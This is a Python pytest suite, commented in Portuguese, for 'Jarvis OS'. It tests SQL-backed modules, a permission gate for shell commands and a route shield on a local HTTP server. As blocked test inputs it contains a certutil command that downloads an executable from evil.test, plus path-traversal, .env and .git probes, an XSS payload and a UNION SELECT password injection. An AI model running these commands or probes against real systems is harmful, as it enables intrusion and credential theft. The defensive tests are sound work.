"""Suíte completa dos 4 Pilares SQL do Jarvis OS e blindagem anti-inspeção/injeção de rotas."""

from __future__ import annotations

import io
import json
import socket
import urllib.error
import urllib.request
from pathlib import Path

import pytest

from jarvis.os_pillars import (
    DynamicEthicsEngine,
    FastWebIntelService,
    JarvisOSPillars,
    PermissionGateService,
    VisualAvatarMemory,
    ensure_pillar_schema,
    get_pillar_distribution,
)
from jarvis.security.route_shield import inspect_request_path
from jarvis.services.esfera_server import EsferaServidor


def _make_png_bytes() -> bytes:
    from PIL import Image
    buf = io.BytesIO()
    Image.new("RGB", (64, 48), (224, 22, 43)).save(buf, format="PNG")
    return buf.getvalue()


def _free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def test_sql_distribution_creates_four_distinct_pillar_groups(tmp_path: Path) -> None:
    db = tmp_path / "os_test.db"
    ensure_pillar_schema(db)
    dist = get_pillar_distribution(db)
    assert dist["journal_mode"] == "WAL"
    assert set(dist["groups"].keys()) == {"visual_avatar", "intellect_web", "dynamic_ethics", "security_gates"}
    assert dist["groups"]["visual_avatar"]["tables"]["os_avatar_state"] == 1


def test_pillar1_visual_avatar_validates_magic_bytes_and_learns(tmp_path: Path) -> None:
    db = tmp_path / "p1.db"
    vis = VisualAvatarMemory(db)
    # Bloqueia arquivo falsificado (HTML disfarçado de PNG)
    with pytest.raises(ValueError):
        vis.analyze_and_remember(b"<html><script>alert(1)</script></html>", filename="fake.png", use_vision_llm=False)

    res = vis.analyze_and_remember(
        _make_png_bytes(),
        filename="painel.png",
        user_lesson="Esta é a paleta vermelha principal do Jarvis.",
        use_vision_llm=False,
    )
    assert res["ok"] and res["media_type"] == "image" and res["format"] == "PNG"
    assert res["width"] == 64 and res["height"] == 48
    assert "paleta vermelha" in res["jarvis_teaching"]

    taught = vis.teach_avatar("Arquitetura SQL", "4 grupos separados em WAL com FTS5.")
    assert taught["ok"]
    status = vis.get_avatar_status()
    assert status["state"]["interactions_count"] == 2
    assert len(status["recent_visual"]) == 2


def test_pillar2_fast_web_intel_caches_in_sql_and_feeds_knowledge(tmp_path: Path) -> None:
    db = tmp_path / "p2.db"
    calls = {"n": 0}

    def fake_provider(query: str, _timeout: float) -> list[dict[str, str]]:
        calls["n"] += 1
        return [{"source": "test", "title": "Python 3.12", "snippet": f"Resultado rápido para {query}", "url": "https://python.org"}]

    web = FastWebIntelService(db, providers=(fake_provider,))
    web.feed_knowledge("Cibersegurança", "Sempre usar queries parametrizadas contra SQL injection.", tags="sql,owasp")
    local = web.search_local_feed("queries parametrizadas")
    assert local and local[0]["topic"] == "Cibersegurança"

    first = web.fast_search("novidades python")
    second = web.fast_search("novidades python")
    assert first["ok"] and not first["cached"] and calls["n"] == 1
    assert second["ok"] and second["cached"] and calls["n"] == 1
    assert second["latency_ms"] < 200


def test_pillar3_dynamic_ethics_discerns_right_wrong_and_caution(tmp_path: Path) -> None:
    db = tmp_path / "p3.db"
    eng = DynamicEthicsEngine(db)
    wrong = eng.evaluate_situation("Quero hackear conta sem autorização")
    caution = eng.evaluate_situation("Vou dar force push sem backup")
    good = eng.evaluate_situation("Vou estudar cibersegurança defensiva e fazer backup")
    assert wrong["verdict"] == "errado"
    assert caution["verdict"] == "atencao"
    assert good["verdict"] == "certo"
    assert eng.tell_joke()["joke"]
    assert len(eng.recent_decisions()) == 3


def test_pillar4_permission_gate_blocks_dangerous_and_tracks_approvals(tmp_path: Path) -> None:
    db = tmp_path / "p4.db"
    gate = PermissionGateService(db)
    blocked = gate.evaluate_and_register("shell", "certutil -urlcache -f https://evil.test/a.exe a.exe")
    assert blocked["blocked"] and blocked["decision"] == "blocked"
    with pytest.raises(ValueError):
        gate.resolve_permission(blocked["id"], approve=True)

    pending = gate.evaluate_and_register("shell", "Remove-Item C:\\temp\\teste.txt")
    assert pending["needs_permission"] and pending["decision"] == "pending"
    resolved = gate.resolve_permission(pending["id"], approve=False)
    assert resolved["decision"] == "denied"


def test_route_shield_blocks_probes_traversal_and_injections() -> None:
    bad_paths = (
        "/.env",
        "/.git/config",
        "/admin/login",
        "/swagger-ui/index.html",
        "/../../etc/passwd",
        "/%2e%2e/%2e%2e/win.ini",
        "/status?q=<script>alert(1)</script>",
        "/status?q=1 UNION SELECT password FROM users",
    )
    for path in bad_paths:
        blocked, reason = inspect_request_path(path, client="127.0.0.1")
        assert blocked, f"Era para bloquear {path}"
        assert reason in ("probe", "traversal", "injection")

    ok_blocked, _ = inspect_request_path("/os-pilares?t=abc123", client="127.0.0.1")
    assert not ok_blocked


def test_esfera_http_os_pillars_media_and_anti_probe(tmp_path: Path) -> None:
    pillars = JarvisOSPillars(tmp_path / "http_os.db")
    port = _free_port()
    srv = EsferaServidor(
        {
            "saude": lambda: {"ok": True},
            "os_pilares": pillars.dashboard,
            "os_pilares_acao": pillars.handle_action,
            "os_midia": pillars.handle_media,
        },
        porta=port,
    )
    assert srv.iniciar()
    try:
        base = f"http://127.0.0.1:{port}"
        # 1. Sondagem /.env deve dar 404 seco + headers anti-indexação
        with pytest.raises(urllib.error.HTTPError) as exc_probe:
            urllib.request.urlopen(f"{base}/.env", timeout=3)
        assert exc_probe.value.code == 404
        assert exc_probe.value.headers.get("X-Robots-Tag") == "noindex, nofollow, noarchive"
        assert "python" not in (exc_probe.value.headers.get("Server") or "").lower()

        # 2. GET /os-pilares sem token -> 401
        with pytest.raises(urllib.error.HTTPError) as exc_unauth:
            urllib.request.urlopen(f"{base}/os-pilares", timeout=3)
        assert exc_unauth.value.code == 401

        # 3. GET /os-pilares com token -> 200 e 4 grupos SQL
        with urllib.request.urlopen(f"{base}/os-pilares?t={srv.token}", timeout=3) as resp:
            dash = json.loads(resp.read().decode("utf-8"))
        assert dash["ok"] and len(dash["sql_distribution"]["groups"]) == 4

        # 4. POST /midia com PNG real + token -> 200
        req_m = urllib.request.Request(
            f"{base}/midia",
            data=_make_png_bytes(),
            headers={
                "Content-Type": "image/png",
                "X-Jarvis-Token": srv.token,
                "X-Media-Name": "teste.png",
                "X-Media-Lesson": "Teste%20visual%20do%20Avatar",
            },
            method="POST",
        )
        with urllib.request.urlopen(req_m, timeout=5) as resp:
            media_out = json.loads(resp.read().decode("utf-8"))
        assert media_out["ok"] and media_out["format"] == "PNG"
    finally:
        srv.parar()
